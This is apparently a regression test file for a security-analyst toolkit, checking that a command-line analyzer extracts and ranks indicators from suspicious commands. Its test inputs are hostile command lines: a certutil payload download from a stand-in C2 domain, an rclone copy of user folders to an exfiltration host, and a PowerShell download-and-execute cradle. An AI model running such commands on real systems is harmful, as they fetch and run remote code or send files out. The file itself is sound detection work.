'use strict';
/**
 * SOC Analyst Toolkit - integration review regression tests.
 *
 * Seams between the merged audit branches (bg, content, extract, cmdline,
 * popup): each test pins a defect that only showed once the branches met.
 * Loads the real popup.js / background.js / triage_prompt.js through the
 * harnesses. Run with: node tests/verify_review_audit.js
 */

const assert = require('assert');
const path = require('path');
const { loadPopupToolkit } = require('./popup_harness.js');

const ROOT = path.join(__dirname, '..');
let passed = 0;
let failed = 0;

function test(name, fn) {
  return Promise.resolve()
    .then(fn)
    .then(() => {
      console.log('[PASS]', name);
      passed++;
    })
    .catch((e) => {
      console.error('[FAIL]', name);
      console.error('  ', e && e.message ? e.message : e);
      failed++;
    });
}

(async () => {
  const harness = await loadPopupToolkit(ROOT);
  const { toolkit } = harness;
  const values = (iocs) => iocs.map((i) => i.value);

  // ---------------------------------------------------------------- cmdline x extract
  console.log('\n--- cmdline pivot vs new file/path IOC types ---');

  await test('cmdline rule pivot ranks network indicators before file paths', () => {
    const r = toolkit.analyzeCommandLine(String.raw`certutil -urlcache -split -f C:\a\1.exe C:\b\2.exe C:\c\3.exe C:\d\4.exe C:\e\5.exe C:\f\6.exe evil-c2.com`);
    const hit = r.matched.find((m) => m.id === 'certutil-fetch');
    assert.ok(hit, 'certutil-fetch must match');
    assert.strictEqual(hit.iocs[0] && hit.iocs[0].value, 'evil-c2.com', 'domain first: ' + values(hit.iocs).join(' | '));
    assert.ok(hit.iocs.length <= 5);
    const rc = toolkit.analyzeCommandLine(String.raw`rclone.exe copy C:\Users\bob\Documents C:\Users\bob\Desktop C:\Users\bob\Downloads C:\Shares C:\Finance mega:exfil --mega-host transfer.example-c2.net`);
    const rhit = rc.matched.find((m) => m.id === 'rclone-exfil');
    assert.ok(rhit && values(rhit.iocs).includes('transfer.example-c2.net'), 'rclone pivot: ' + (rhit && values(rhit.iocs).join(' | ')));
  });

  await test('cmdline rule pivot keeps source order within a rank', () => {
    const r = toolkit.analyzeCommandLine("powershell -c \"IEX(New-Object Net.WebClient).DownloadString('http://45.137.21.9/a.ps1')\"");
    const hit = r.matched.find((m) => m.id === 'cradle-combo');
    assert.strictEqual(JSON.stringify(values(hit.iocs).slice(0, 2)), JSON.stringify(['http://45.137.21.9/a.ps1', '45.137.21.9']));
  });

  // __MORE_TESTS__

  console.log('\nTest Summary:');
  console.log(`  Passed: ${passed}`);
  console.log(`  Failed: ${failed}`);
  console.log('========================================');
  process.exit(failed ? 1 : 0);
})().catch((e) => {
  console.error(e);
  process.exit(1);
});
